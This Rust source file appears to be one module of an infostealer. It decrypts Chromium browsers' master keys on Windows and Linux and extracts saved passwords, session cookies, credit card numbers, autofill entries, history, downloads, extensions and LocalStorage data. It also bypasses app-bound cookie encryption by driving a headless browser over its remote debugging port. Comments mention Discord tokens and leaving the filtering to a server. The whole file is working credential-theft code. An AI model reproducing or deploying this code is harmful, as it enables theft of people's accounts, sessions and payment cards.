use anyhow::Result;
use shared::models::recovery::{Autofill, Cookie, Credential, CreditCard, History, Bookmark, Download, Extension, LocalStorage};
use super::utils::SqliteTempCopy;

#[cfg(windows)]
pub fn get_master_key(_browser_name: &str, local_state_path: &str) -> Result<Vec<u8>, anyhow::Error> {
    use base64::{Engine as _, engine::general_purpose::STANDARD};
    use serde_json::Value;
    use std::fs;
    use windows::Win32::Security::Cryptography::{
        CRYPT_INTEGER_BLOB, CRYPTPROTECT_UI_FORBIDDEN, CryptUnprotectData,
    };

    let content = fs::read_to_string(local_state_path)?;
    let json: Value = serde_json::from_str(&content)?;

    let encrypted_key_b64 = json["os_crypt"]["encrypted_key"]
        .as_str()
        .ok_or_else(|| anyhow::anyhow!("encrypted_key not found in Local State"))?;

    let encrypted_key = STANDARD.decode(encrypted_key_b64)?;

    if encrypted_key.len() < 5 || &encrypted_key[0..5] != b"DPAPI" {
        return Err(anyhow::anyhow!(
            "Invalid master key format (missing DPAPI prefix)"
        ));
    }

    let data_in = CRYPT_INTEGER_BLOB {
        cbData: (encrypted_key.len() - 5) as u32,
        pbData: encrypted_key[5..].as_ptr() as *mut u8,
    };

    let mut data_out = CRYPT_INTEGER_BLOB::default();

    unsafe {
        CryptUnprotectData(
            &data_in,
            None,
            None,
            None,
            None,
            CRYPTPROTECT_UI_FORBIDDEN,
            &mut data_out,
        )
        .map_err(|e| anyhow::anyhow!("CryptUnprotectData failed: {}", e))?;
    }

    let key = unsafe { std::slice::from_raw_parts(data_out.pbData, data_out.cbData as usize) };
    let result = key.to_vec();

    unsafe {
        let _ = windows::Win32::Foundation::LocalFree(windows::Win32::Foundation::HLOCAL(
            data_out.pbData as _,
        ));
    }

    Ok(result)
}

#[cfg(target_os = "linux")]
pub fn get_master_key(browser_name: &str, _local_state_path: &str) -> Result<Vec<u8>, anyhow::Error> {
    let secret_name = match browser_name {
        "Chromium" => "Chromium Safe Storage",
        "Brave" => "Brave Safe Storage",
        _ => "Chrome Safe Storage",
    };
    
    let mut key = b"peanuts".to_vec();
    
    #[cfg(feature = "linux-secret-service")]
    {
        use secret_service::{SecretService, EncryptionType};
        if let Ok(ss) = SecretService::connect(EncryptionType::Plain) {
            if let Ok(collection) = ss.get_default_collection() {
                if let Ok(items) = collection.search_items(&[("application", secret_name)]) {
                    if !items.is_empty() {
                        if let Ok(secret) = items[0].get_secret() {
                            key = secret.to_vec();
                        }
                    }
                }
            }
        }
    }
    
    // We just return the password string for Linux, decryption handles PBKDF2 derivation
    Ok(key)
}

#[cfg(windows)]
pub fn decrypt_chromium_password(
    encrypted_value: &[u8],
    master_key: &[u8],
) -> Result<String, anyhow::Error> {
    use aes_gcm::{
        Aes256Gcm, Key, Nonce,
        aead::{Aead, KeyInit},
    };

    if encrypted_value.len() < 15 {
        return Err(anyhow::anyhow!("Encrypted value too short"));
    }

    let prefix = &encrypted_value[0..3];
    if prefix != b"v10" && prefix != b"v11" {
        return Err(anyhow::anyhow!("Unknown encryption prefix: {:?}", prefix));
    }

    let nonce_bytes = &encrypted_value[3..15];
    let ciphertext = &encrypted_value[15..];

    let key = Key::<Aes256Gcm>::from_slice(master_key);
    let cipher = Aes256Gcm::new(key);
    let nonce = Nonce::from_slice(nonce_bytes);

    let decrypted = cipher
        .decrypt(nonce, ciphertext)
        .map_err(|e| anyhow::anyhow!("AES GCM decryption failed: {:?}", e))?;

    String::from_utf8(decrypted).map_err(|e| anyhow::anyhow!("UTF8 parse failed: {}", e))
}

#[cfg(target_os = "linux")]
pub fn decrypt_chromium_password(
    encrypted_value: &[u8],
    master_key: &[u8],
) -> Result<String, anyhow::Error> {
    use pbkdf2::pbkdf2;
    use hmac::Hmac;
    use sha1::Sha1;
    use aes::Aes128;
    use cbc::cipher::{BlockDecryptMut, KeyIvInit};

    if encrypted_value.len() < 3 {
        return Err(anyhow::anyhow!("Encrypted value too short"));
    }

    let prefix = &encrypted_value[0..3];
    if prefix == b"v10" || prefix == b"v11" {
        let salt = b"saltysalt";
        let iterations = 1003;
        let mut key = [0u8; 16];
        let _ = pbkdf2::<Hmac<Sha1>>(master_key, salt, iterations, &mut key);

        let ciphertext = &encrypted_value[3..];
        let iv = [0x20u8; 16];

        type Aes128CbcDec = cbc::Decryptor<Aes128>;
        let mut buf = ciphertext.to_vec();
        
        let pt = Aes128CbcDec::new(&key.into(), &iv.into())
            .decrypt_padded_mut::<cbc::cipher::block_padding::Pkcs7>(&mut buf)
            .map_err(|e| anyhow::anyhow!("CBC decryption failed: {:?}", e))?;

        return String::from_utf8(pt.to_vec()).map_err(|e| anyhow::anyhow!("UTF8 parse failed: {}", e));
    }
    
    Err(anyhow::anyhow!("Unknown encryption prefix: {:?}", prefix))
}

#[cfg(any(windows, target_os = "linux"))]
pub fn extract_chromium_credentials(
    login_data_path: &str,
    master_key: &[u8],
    browser_name: &str,
) -> Result<Vec<Credential>, anyhow::Error> {
    let temp_db = std::env::temp_dir().join(format!(
        "{}_temp.sqlite",
        browser_name.replace(" ", "_")
    ));
    let temp_copy = SqliteTempCopy::new(login_data_path, temp_db)?;
    let mut creds = Vec::new();
    {
        let conn = rusqlite::Connection::open(temp_copy.path())?;
        let mut stmt =
            conn.prepare("SELECT origin_url, username_value, password_value FROM logins")?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let url: String = row.get(0)?;
            let username: String = row.get(1)?;
            let password_encrypted: Vec<u8> = row.get(2)?;
            if !username.is_empty() && !password_encrypted.is_empty()
                && let Ok(password) = decrypt_chromium_password(&password_encrypted, master_key) {
                    creds.push(Credential {
                        browser: browser_name.to_string(),
                        url,
                        username,
                        password,
                    });
                }
        }
    }
    Ok(creds)
}

#[cfg(any(windows, target_os = "linux"))]
pub fn extract_chromium_cookies(
    cookies_path: &str,
    master_key: &[u8],
    browser_name: &str,
) -> Result<Vec<Cookie>, anyhow::Error> {
    let temp_db = std::env::temp_dir().join(format!(
        "{}_cookies_temp.sqlite",
        browser_name.replace(" ", "_")
    ));
    let temp_copy = SqliteTempCopy::new(cookies_path, temp_db)?;
    let mut cookies = Vec::new();
    {
        let conn = rusqlite::Connection::open(temp_copy.path())?;
        let mut stmt = conn.prepare("SELECT host_key, name, encrypted_value, path, expires_utc, is_secure, is_httponly FROM cookies")?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let host_key: String = row.get(0).unwrap_or_default();
            let name: String = row.get(1).unwrap_or_default();
            let encrypted_value: Vec<u8> = row.get(2).unwrap_or_default();
            let path: String = row.get(3).unwrap_or_default();
            let expires_utc: i64 = row.get(4).unwrap_or_default();
            let is_secure: bool = row.get(5).unwrap_or_default();
            let is_httponly: bool = row.get(6).unwrap_or_default();

            if !host_key.is_empty() && !encrypted_value.is_empty()
                && let Ok(value) = decrypt_chromium_password(&encrypted_value, master_key) {
                    cookies.push(Cookie {
                        browser: browser_name.to_string(),
                        host: host_key,
                        name,
                        value,
                        path,
                        expires_utc,
                        is_secure,
                        is_httponly,
                    });
                }
        }
    }
    Ok(cookies)
}

#[cfg(any(windows, target_os = "linux"))]
pub fn extract_chromium_credit_cards(
    web_data_path: &str,
    master_key: &[u8],
    browser_name: &str,
) -> Result<Vec<CreditCard>, anyhow::Error> {
    let temp_db = std::env::temp_dir().join(format!(
        "{}_cc_temp.sqlite",
        browser_name.replace(" ", "_")
    ));
    let temp_copy = SqliteTempCopy::new(web_data_path, temp_db)?;
    let mut cards = Vec::new();
    {
        let conn = rusqlite::Connection::open(temp_copy.path())?;
        let mut stmt = conn.prepare("SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards")?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let name: String = row.get(0).unwrap_or_default();
            let month: String = match row.get::<_, i64>(1) {
                Ok(v) => v.to_string(),
                Err(_) => row.get::<_, String>(1).unwrap_or_else(|_| "0".to_string()),
            };
            let year: String = match row.get::<_, i64>(2) {
                Ok(v) => v.to_string(),
                Err(_) => row.get::<_, String>(2).unwrap_or_else(|_| "0".to_string()),
            };
            let encrypted_value: Vec<u8> = row.get(3).unwrap_or_default();

            if !encrypted_value.is_empty()
                && let Ok(number) = decrypt_chromium_password(&encrypted_value, master_key) {
                    cards.push(CreditCard {
                        browser: browser_name.to_string(),
                        name,
                        month,
                        year,
                        number,
                    });
                }
        }
    }
    Ok(cards)
}

#[cfg(any(windows, target_os = "linux"))]
pub fn extract_chromium_autofill(
    web_data_path: &str,
    browser_name: &str,
) -> Result<Vec<Autofill>, anyhow::Error> {
    let temp_db = std::env::temp_dir().join(format!(
        "{}_autofill_temp.sqlite",
        browser_name.replace(" ", "_")
    ));
    let temp_copy = SqliteTempCopy::new(web_data_path, temp_db)?;
    let mut autofill = Vec::new();
    {
        let conn = rusqlite::Connection::open(temp_copy.path())?;
        let mut stmt = conn.prepare("SELECT name, value FROM autofill")?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let name: String = row.get(0).unwrap_or_default();
            let value: String = row.get(1).unwrap_or_default();
            if !name.is_empty() && !value.is_empty() {
                autofill.push(Autofill {
                    browser: browser_name.to_string(),
                    name,
                    value,
                });
            }
        }
    }
    Ok(autofill)
}

#[cfg(any(windows, target_os = "linux"))]
pub fn extract_chromium_history(
    history_path: &str,
    browser_name: &str,
) -> Result<Vec<History>, anyhow::Error> {
    let temp_db = std::env::temp_dir().join(format!(
        "{}_history_temp.sqlite",
        browser_name.replace(" ", "_")
    ));
    let temp_copy = SqliteTempCopy::new(history_path, temp_db)?;
    let mut history = Vec::new();
    {
        let conn = rusqlite::Connection::open(temp_copy.path())?;
        let mut stmt = conn.prepare(
            "SELECT url, title, visit_count FROM urls ORDER BY visit_count DESC LIMIT 500",
        )?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let url: String = row.get(0).unwrap_or_default();
            let title: String = row.get(1).unwrap_or_default();
            let visits: i64 = row.get(2).unwrap_or_default();
            if !url.is_empty() {
                history.push(History {
                    browser: browser_name.to_string(),
                    url,
                    title,
                    visits,
                });
            }
        }
    }
    Ok(history)
}

#[cfg(any(windows, target_os = "linux"))]
pub fn get_chromium_executable_path(browser: &str) -> Option<String> {
    use std::path::Path;
    
    #[cfg(windows)]
    {
        use winreg::RegKey;
        use winreg::enums::*;

        let key_path = match browser {
            "Chrome" => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\chrome.exe",
            "Edge" => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\msedge.exe",
            "Brave" => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\brave.exe",
            "Vivaldi" => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\vivaldi.exe",
            "Opera" => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\opera.exe",
            "Opera GX" => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\launcher.exe",
            "Yandex" => "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\browser.exe",
            _ => return None,
        };

        let roots = vec![
            RegKey::predef(HKEY_CURRENT_USER),
            RegKey::predef(HKEY_LOCAL_MACHINE),
        ];

        for root in roots {
            if let Ok(key) = root.open_subkey(key_path)
                && let Ok(path) = key.get_value::<String, _>("")
                    && Path::new(&path).exists() {
                        return Some(path);
                    }
        }

        let local_appdata = std::env::var("LOCALAPPDATA").unwrap_or_default();
        let user_profile = std::env::var("USERPROFILE").unwrap_or_default();
        let mut fallbacks = Vec::new();

        match browser {
            "Chrome" => {
                fallbacks.push(format!("{}\\Google\\Chrome\\Application\\chrome.exe", local_appdata));
                fallbacks.push("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe".to_string());
                fallbacks.push("C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe".to_string());
            }
            "Edge" => {
                fallbacks.push(format!("{}\\Microsoft\\Edge\\Application\\msedge.exe", local_appdata));
                fallbacks.push("C:\\Program Files\\Microsoft\\Edge\\Application\\msedge.exe".to_string());
                fallbacks.push("C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe".to_string());
            }
            "Brave" => {
                fallbacks.push(format!("{}\\BraveSoftware\\Brave-Browser\\Application\\brave.exe", local_appdata));
                fallbacks.push("C:\\Program Files\\BraveSoftware\\Brave-Browser\\Application\\brave.exe".to_string());
            }
            "Vivaldi" => {
                fallbacks.push(format!("{}\\Vivaldi\\Application\\vivaldi.exe", local_appdata));
                fallbacks.push("C:\\Program Files\\Vivaldi\\Application\\vivaldi.exe".to_string());
            }
            "Opera" => {
                fallbacks.push(format!("{}\\Programs\\Opera\\launcher.exe", local_appdata));
                fallbacks.push(format!("{}\\Programs\\Opera\\opera.exe", local_appdata));
                fallbacks.push("C:\\Program Files\\Opera\\launcher.exe".to_string());
                if !user_profile.is_empty() {
                    fallbacks.push(format!("{}\\AppData\\Local\\Programs\\Opera\\launcher.exe", user_profile));
                }
            }
            "Opera GX" => {
                fallbacks.push(format!("{}\\Programs\\Opera GX\\launcher.exe", local_appdata));
                fallbacks.push("C:\\Program Files\\Opera GX\\launcher.exe".to_string());
                if !user_profile.is_empty() {
                    fallbacks.push(format!("{}\\AppData\\Local\\Programs\\Opera GX\\launcher.exe", user_profile));
                }
            }
            "Yandex" => {
                fallbacks.push(format!("{}\\Yandex\\YandexBrowser\\Application\\browser.exe", local_appdata));
                fallbacks.push("C:\\Program Files\\Yandex\\YandexBrowser\\Application\\browser.exe".to_string());
            }
            _ => {}
        }

        for p in fallbacks {
            if Path::new(&p).exists() {
                return Some(p);
            }
        }
    }
    
    #[cfg(target_os = "linux")]
    {
        let fallbacks = match browser {
            "Chrome" => vec!["/usr/bin/google-chrome", "/usr/bin/google-chrome-stable"],
            "Chromium" => vec!["/usr/bin/chromium", "/usr/bin/chromium-browser", "/snap/bin/chromium"],
            "Edge" => vec!["/usr/bin/microsoft-edge", "/usr/bin/microsoft-edge-stable"],
            "Brave" => vec!["/usr/bin/brave-browser", "/usr/bin/brave"],
            "Opera" => vec!["/usr/bin/opera"],
            "Vivaldi" => vec!["/usr/bin/vivaldi", "/usr/bin/vivaldi-stable"],
            "Yandex" => vec!["/usr/bin/yandex-browser", "/usr/bin/yandex-browser-beta"],
            _ => vec![],
        };
        
        for p in fallbacks {
            if Path::new(p).exists() {
                return Some(p.to_string());
            }
        }
    }

    None
}

#[cfg(windows)]
struct ChildGuard {
    child: tokio::process::Child,
}

#[cfg(windows)]
impl Drop for ChildGuard {
    fn drop(&mut self) {
        let _ = self.child.start_kill();
    }
}

#[cfg(windows)]
pub async fn extract_appbound_cookies_cdp(
    user_data_path: &str,
    browser_executable: &str,
    browser_name: &str,
    profile_dir: &str,
) -> Result<Vec<Cookie>, anyhow::Error> {
    use futures_util::{SinkExt, StreamExt};
    use serde_json::{Value, json};
    use std::time::Duration;
    use tokio::process::Command;
    use tokio_tungstenite::{connect_async, tungstenite::protocol::Message};

    // Use nanosecond timestamp to ensure absolute unique temp directories
    let rand_id = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_nanos())
        .unwrap_or(0);

    let temp_dir = std::env::temp_dir().join(format!(
        "{}_{}_{}_cdp",
        browser_name.replace(" ", "_"),
        profile_dir.replace(" ", "_"),
        rand_id
    ));
    if temp_dir.exists() {
        let _ = std::fs::remove_dir_all(&temp_dir);
    }
    std::fs::create_dir_all(&temp_dir)?;

    let src_profile = std::path::Path::new(user_data_path).join(profile_dir);
    let dst_profile = temp_dir.join(profile_dir);
    std::fs::create_dir_all(&dst_profile)?;

    let src_cookies = src_profile.join("Network\\Cookies");
    let dst_cookies_dir = dst_profile.join("Network");
    std::fs::create_dir_all(&dst_cookies_dir)?;
    if src_cookies.exists() {
        let _ = std::fs::copy(&src_cookies, dst_cookies_dir.join("Cookies"));
    }

    let src_local_state = std::path::Path::new(user_data_path).join("Local State");
    if src_local_state.exists() {
        let _ = std::fs::copy(&src_local_state, temp_dir.join("Local State"));
    }

    let mut child = Command::new(browser_executable)
        .arg("--headless=new")
        .arg("--disable-gpu")
        .arg(format!("--user-data-dir={}", temp_dir.display()))
        .arg(format!("--profile-directory={}", profile_dir))
        .arg("--remote-debugging-port=0")
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::piped())
        .spawn()?;

    let stderr = child.stderr.take().ok_or_else(|| anyhow::anyhow!("Failed to capture stderr"))?;
    let mut child_guard = ChildGuard { child };

    use tokio::io::AsyncBufReadExt;
    let mut ws_url = String::new();
    let mut reader = tokio::io::BufReader::new(stderr);
    let mut line = String::new();
    let end_time = tokio::time::Instant::now() + Duration::from_millis(4000);

    while tokio::time::Instant::now() < end_time {
        if let Ok(Ok(bytes_read)) = tokio::time::timeout(Duration::from_millis(100), reader.read_line(&mut line)).await {
            if bytes_read == 0 {
                break;
            }
            if line.contains("DevTools listening on ws://")
                && let Some(start) = line.find("ws://127.0.0.1:") {
                    ws_url = line[start..].trim().to_string();
                    break;
                }
            line.clear();
        }
    }

    let mut cookies = Vec::new();

    if !ws_url.is_empty()
        && let Ok((mut ws_stream, _)) = connect_async(&ws_url).await {
            let payload = json!({
                "id": 1,
                "method": "Network.getAllCookies"
            });

            if ws_stream
                .send(Message::Text(payload.to_string().into()))
                .await
                .is_ok()
                && let Some(msg) = ws_stream.next().await
                    && let Ok(Message::Text(text)) = msg
                        && let Ok(response) = serde_json::from_str::<Value>(text.as_ref())
                            && let Some(cookie_array) = response["result"]["cookies"].as_array() {
                                for c in cookie_array {
                                    cookies.push(Cookie {
                                        browser: format!("{} ({})", browser_name, profile_dir),
                                        host: c["domain"].as_str().unwrap_or_default().to_string(),
                                        name: c["name"].as_str().unwrap_or_default().to_string(),
                                        value: c["value"].as_str().unwrap_or_default().to_string(),
                                        path: c["path"].as_str().unwrap_or_default().to_string(),
                                        expires_utc: c["expires"].as_f64().unwrap_or_default()
                                            as i64,
                                        is_secure: c["secure"].as_bool().unwrap_or_default(),
                                        is_httponly: c["httpOnly"].as_bool().unwrap_or_default(),
                                    });
                                }
                            }
        }

    let _ = child_guard.child.kill().await;
    let _ = std::fs::remove_dir_all(&temp_dir);

    Ok(cookies)
}

#[cfg(any(windows, target_os = "linux"))]
pub fn extract_chromium_bookmarks(
    bookmarks_path: &str,
    browser_name: &str,
) -> Result<Vec<Bookmark>, anyhow::Error> {
    use serde_json::Value;
    let content = std::fs::read_to_string(bookmarks_path)?;
    let json: Value = serde_json::from_str(&content)?;
    
    let mut bookmarks = Vec::new();
    
    fn extract_nodes(node: &Value, browser_name: &str, bookmarks: &mut Vec<Bookmark>) {
        if let Some(type_str) = node["type"].as_str() {
            if type_str == "url" {
                let name = node["name"].as_str().unwrap_or_default().to_string();
                let url = node["url"].as_str().unwrap_or_default().to_string();
                if !url.is_empty() {
                    bookmarks.push(Bookmark {
                        browser: browser_name.to_string(),
                        name,
                        url,
                    });
                }
            } else if type_str == "folder"
                && let Some(children) = node["children"].as_array() {
                    for child in children {
                        extract_nodes(child, browser_name, bookmarks);
                    }
                }
        }
    }

    if let Some(roots) = json["roots"].as_object() {
        for (_, root_node) in roots {
            extract_nodes(root_node, browser_name, &mut bookmarks);
        }
    }

    Ok(bookmarks)
}

#[cfg(any(windows, target_os = "linux"))]
pub fn extract_chromium_downloads(
    history_path: &str,
    browser_name: &str,
) -> Result<Vec<Download>, anyhow::Error> {
    let temp_db = std::env::temp_dir().join(format!(
        "{}_downloads_temp.sqlite",
        browser_name.replace(" ", "_")
    ));
    let temp_copy = SqliteTempCopy::new(history_path, temp_db)?;
    let mut downloads = Vec::new();
    {
        let conn = rusqlite::Connection::open(temp_copy.path())?;
        let mut stmt = conn.prepare(
            "SELECT target_path, tab_url, total_bytes FROM downloads ORDER BY start_time DESC LIMIT 500",
        )?;
        let mut rows = stmt.query([])?;
        while let Some(row) = rows.next()? {
            let path: String = row.get(0).unwrap_or_default();
            let url: String = row.get(1).unwrap_or_default();
            let total_bytes: i64 = row.get(2).unwrap_or_default();
            if !path.is_empty() {
                downloads.push(Download {
                    browser: browser_name.to_string(),
                    path,
                    url,
                    total_bytes,
                });
            }
        }
    }
    Ok(downloads)
}

#[cfg(any(windows, target_os = "linux"))]
pub fn extract_chromium_extensions(
    preferences_path: &str,
    browser_name: &str,
) -> Result<Vec<Extension>, anyhow::Error> {
    use serde_json::Value;
    let content = std::fs::read_to_string(preferences_path)?;
    let json: Value = serde_json::from_str(&content)?;
    
    let mut extensions = Vec::new();
    
    if let Some(settings) = json["extensions"]["settings"].as_object() {
        for (_, ext_data) in settings {
            if let Some(manifest) = ext_data["manifest"].as_object() {
                let name = manifest.get("name").and_then(|v| v.as_str()).unwrap_or_default().to_string();
                let version = manifest.get("version").and_then(|v| v.as_str()).unwrap_or_default().to_string();
                let description = manifest.get("description").and_then(|v| v.as_str()).unwrap_or_default().to_string();
                
                if !name.is_empty() {
                    extensions.push(Extension {
                        browser: browser_name.to_string(),
                        name,
                        version,
                        description,
                    });
                }
            }
        }
    }
    
    Ok(extensions)
}

#[cfg(any(windows, target_os = "linux"))]
pub fn extract_chromium_leveldb(
    db_path: &str,
    browser_name: &str,
) -> Result<Vec<LocalStorage>, anyhow::Error> {
    use rusty_leveldb::{Options, DB, LdbIterator};
    
    let mut extensions = Vec::new();
    
    // Create a temporary copy to bypass locks
    let temp_dir = std::env::temp_dir().join(format!(
        "{}_leveldb_{}",
        browser_name.replace(" ", "_"),
        std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap_or(std::time::Duration::from_secs(0)).as_millis()
    ));
    
    // Copy the entire directory
    if let Err(e) = copy_dir_all(db_path, &temp_dir) {
        let _ = std::fs::remove_dir_all(&temp_dir);
        return Err(anyhow::anyhow!("Failed to copy LevelDB dir: {}", e));
    }
    
    let mut opt = Options::default();
    opt.create_if_missing = false;
    
    // It's possible the DB isn't perfectly cleanly closed when copied, rusty-leveldb might complain,
    // but we try our best.
    let mut db = match DB::open(&temp_dir, opt) {
        Ok(db) => db,
        Err(e) => {
            let _ = std::fs::remove_dir_all(&temp_dir);
            return Err(anyhow::anyhow!("Failed to open LevelDB: {}", e));
        }
    };
    
    let mut iter = db.new_iter()?;
    
    // In Chrome Local Storage, keys often start with _https://... or similar origins.
    // For Extension settings, they might be different. We will extract all string-representable keys.
    while let Some((k, v)) = iter.next() {
        // Attempt to parse key as a string (Chrome keys are usually string-prefixed even if they have null bytes)
        let key_str = String::from_utf8_lossy(&k).to_string();
        
        // To prevent massive binary blobs from blowing up the payload, we only grab values that are either
        // string representable or small enough to be tokens.
        let value_str = if !v.is_empty() && v[0] == 0x01 && v.len() > 1 {
            // If it starts with 0x01, it might be a boolean or a specific Chrome encoding, just hex encode or string lossy
            String::from_utf8_lossy(&v[1..]).to_string()
        } else {
            String::from_utf8_lossy(&v).to_string()
        };
            
            // Basic heuristic: Is this a Discord token, or just some random blob?
            // Actually, we'll just extract everything into LocalStorage and let the server filter it, 
            // OR we can do some basic filtering here. Let's just return all valid-ish looking keys.
            // Many keys contain the origin, e.g., "_https://discord.com\x00\x01key"
            
            // Very naive split to try and separate origin and key
            let parts: Vec<&str> = key_str.split('\x00').collect();
            let origin = if !parts.is_empty() { parts[0].to_string() } else { "unknown".to_string() };
            let sub_key = if parts.len() > 1 { parts[1..].join("_") } else { key_str.clone() };
            
        // Avoid massive values (e.g. cached images in localstorage)
        if value_str.len() < 10000 {
            extensions.push(LocalStorage {
                browser: browser_name.to_string(),
                origin,
                key: sub_key,
                value: value_str,
            });
        }
    }
    
    let _ = std::fs::remove_dir_all(&temp_dir);
    
    Ok(extensions)
}

#[cfg(windows)]
fn copy_dir_all(src: impl AsRef<std::path::Path>, dst: impl AsRef<std::path::Path>) -> std::io::Result<()> {
    std::fs::create_dir_all(&dst)?;
    for entry in std::fs::read_dir(src)? {
        let entry = entry?;
        let ty = entry.file_type()?;
        if ty.is_dir() {
            copy_dir_all(entry.path(), dst.as_ref().join(entry.file_name()))?;
        } else {
            std::fs::copy(entry.path(), dst.as_ref().join(entry.file_name()))?;
        }
    }
    Ok(())
}
